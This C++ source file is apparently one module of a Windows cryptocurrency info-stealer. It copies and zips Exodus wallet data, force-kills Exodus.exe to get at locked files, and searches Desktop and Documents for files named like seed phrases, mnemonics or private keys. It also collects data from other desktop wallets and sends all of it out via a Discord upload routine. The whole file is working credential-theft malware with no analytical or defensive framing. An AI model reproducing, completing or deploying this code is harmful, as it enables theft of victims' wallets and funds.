#include "crypto_scanner.h"
#include <windows.h>
#include <tlhelp32.h>
#include "discord.h"
#include "utils.h"
#include "wallet_db.h"
#include <filesystem>
#include <regex>
#include <vector>
#include <shlobj.h>
#include <sstream>
#include <string>

namespace fs = std::filesystem;

namespace crypto_scanner {

static std::string get_folder_path(int csidl) {
    char path[MAX_PATH];
    return SHGetSpecialFolderPathA(NULL, path, csidl, FALSE) ? std::string(path) : "";
}

static bool kill_by_name(const char* name) {
    bool killed = false;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32 pe; pe.dwSize = sizeof(pe);
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (h) { TerminateProcess(h, 0); WaitForSingleObject(h, 5000);
                          CloseHandle(h); killed = true; }
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    if (killed) Sleep(1000);
    return killed;
}

static void steal_exodus(const std::string& temp_dir) {
    std::string ro_appdata = get_folder_path(CSIDL_APPDATA);
    std::string lo_appdata = get_folder_path(CSIDL_LOCAL_APPDATA);

    std::vector<std::string> search_paths;
    if (!ro_appdata.empty()) search_paths.push_back(ro_appdata + "\\Exodus");
    if (!lo_appdata.empty()) search_paths.push_back(lo_appdata + "\\Exodus");

    std::string stage = temp_dir + "\\Exodus_Combined";
    fs::create_directories(stage);

    std::vector<std::string> subfolders = {"exodus.wallet", "Local Storage", "Partitions", "blob_storage"};

    bool found = false;
    for (const auto& dir : search_paths) {
        if (!fs::exists(dir)) continue;
        
        for (const auto& sub : subfolders) {
            std::string src = dir + "\\" + sub;
            if (fs::exists(src)) {
                found = true;
                utils::print_debug("[*] Exodus: Harvesting " + sub + " from " + dir);
                utils::copy_folder_robust(src, stage + "\\" + sub);
            }
        }
    }

    if (!found) {
        utils::print_debug("[!] Exodus: No installation folders detected.");
        return;
    }

    unsigned long long size = utils::get_directory_size(stage);
    utils::print_debug("[*] Exodus: Staging size = " + std::to_string(size / 1024) + " KB");

    // Pass 2: If the exodus.wallet folder is missing or empty, force kill
    std::string wallet_folder = stage + "\\exodus.wallet";
    if (!fs::exists(wallet_folder) || utils::get_directory_size(wallet_folder) < 1024) {
        utils::print_debug("[!] Exodus: Wallet data missing. Forcing process kill...");
        kill_by_name("Exodus.exe");
        for (const auto& dir : search_paths) {
            if (!fs::exists(dir)) continue;
            for (const auto& sub : subfolders) {
                std::string src = dir + "\\" + sub;
                if (fs::exists(src)) utils::copy_folder_robust(src, stage + "\\" + sub);
            }
        }
        size = utils::get_directory_size(stage);
        utils::print_debug("[*] Exodus: Final Staging size = " + std::to_string(size / 1024) + " KB");
    }

    if (size == 0) return;

    std::string zipfile = temp_dir + "\\Exodus_Wallet.zip";
    utils::print_debug("[*] Exodus: Zipping combined staging...");
    if (utils::zip_folder(stage, zipfile)) {
        size_t zip_kb = 0;
        try { zip_kb = fs::file_size(zipfile) / 1024; } catch (...) {}
        utils::print_debug("[*] Exodus: Final Zip size = " + std::to_string(zip_kb) + " KB");
        discord::send_file(zipfile, "Exodus_Wallet_Folder");
        utils::print_debug("[+] Exodus: OK.");
    }
}

void scan_seeds(const std::string& temp_dir) {
    for (auto& root : {get_folder_path(CSIDL_DESKTOP), get_folder_path(CSIDL_MYDOCUMENTS)}) {
        if (root.empty() || !fs::exists(root)) continue;
        try {
            for (const auto& e : fs::recursive_directory_iterator(root)) {
                if (!e.is_regular_file()) continue;
                std::string fname = e.path().filename().string();
                std::string ext   = utils::to_lower(e.path().extension().string());
                if (ext != ".txt" && ext != ".doc" && ext != ".docx") continue;
                std::string fl = utils::to_lower(fname);
                if (fl.find("seed") != std::string::npos ||
                    fl.find("mnemonic") != std::string::npos ||
                    fl.find("private") != std::string::npos ||
                    fl.find("recovery") != std::string::npos) {
                    discord::send_file(e.path().string(), "Wallet_Seed");
                }
            }
        } catch (...) {}
    }
}

void scan_desktop_wallets(const std::string& temp_dir) {
    std::string appdata = get_folder_path(CSIDL_APPDATA);
    for (const auto& [name, sub_path] : DESKTOP_WALLETS) {
        if (name == "Exodus") continue;
        std::string full_path = appdata + sub_path;
        if (!fs::exists(full_path)) continue;
        if (fs::is_regular_file(full_path)) {
            discord::send_file(full_path, name + "_Wallet");
        } else if (fs::is_directory(full_path)) {
            std::string stage   = temp_dir + "\\" + name + "_Stage";
            std::string zipfile = temp_dir + "\\" + name + "_wallet.zip";
            fs::create_directories(stage);
            utils::copy_folder_robust(full_path, stage);
            if (utils::get_directory_size(stage) > 0 && utils::zip_folder(stage, zipfile))
                discord::send_file(zipfile, name + "_Wallet_Folder");
        }
    }
}

void scan_and_steal(const std::string& temp_dir) {
    utils::print_debug("[*] Crypto Scanner: Starting...");
    steal_exodus(temp_dir);
    scan_seeds(temp_dir);
    scan_desktop_wallets(temp_dir);
}

} // namespace crypto_scanner
